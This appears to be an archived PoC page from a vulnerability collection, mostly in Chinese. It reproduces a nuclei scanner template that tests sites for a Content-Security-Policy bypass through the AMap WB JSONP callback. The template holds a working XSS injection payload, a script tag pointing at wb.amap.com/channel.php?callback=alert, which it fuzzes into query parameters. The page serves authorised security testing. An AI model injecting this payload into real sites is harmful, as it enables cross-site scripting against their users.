---
title: 'amap-wb-csp-bypass: Content-Security-Policy Bypass - AMap WB'
cve: ''
severity: 中危
type: ''
vendor: ''
product: amap
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/amap-wb-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/tqWpEPyXyFMx71fzFPbZG0e1HI4PmUa34ESUG7jYTpmKNTknSZWjIezIv7yehYniTJ_FPvAOyDKePMr-eJdHM4DZ2kmZGjKNkY4T4Xx2ICx6
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
---

# amap-wb-csp-bypass: Content-Security-Policy Bypass - AMap WB

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tqWpEPyXyFMx71fzFPbZG0e1HI4PmUa34ESUG7jYTpmKNTknSZWjIezIv7yehYniTJ_FPvAOyDKePMr-eJdHM4DZ2kmZGjKNkY4T4Xx2ICx6) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：amap
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: amap-wb-csp-bypass

info:
  name: Content-Security-Policy Bypass - AMap WB
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,amap-wb,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "amap.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: amap_wb_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://wb.amap.com/channel.php?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "amap_wb_csp_xss == true"
# digest: 490a0046304402201664703b1914916aa8a65e917012ad398a4d8fee3f7c433ad76651e7e8c4481e02206c17c2b349a4b775b70b8165341be1bda353e6c6287865eb66d6874a8b6c5592:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_amap-wb-csp-bypass-content-security-policy-bypass-amap-wb.yaml`](../../pocs/2025/2025_amap-wb-csp-bypass-content-security-policy-bypass-amap-wb.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/amap-wb-csp-bypass.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
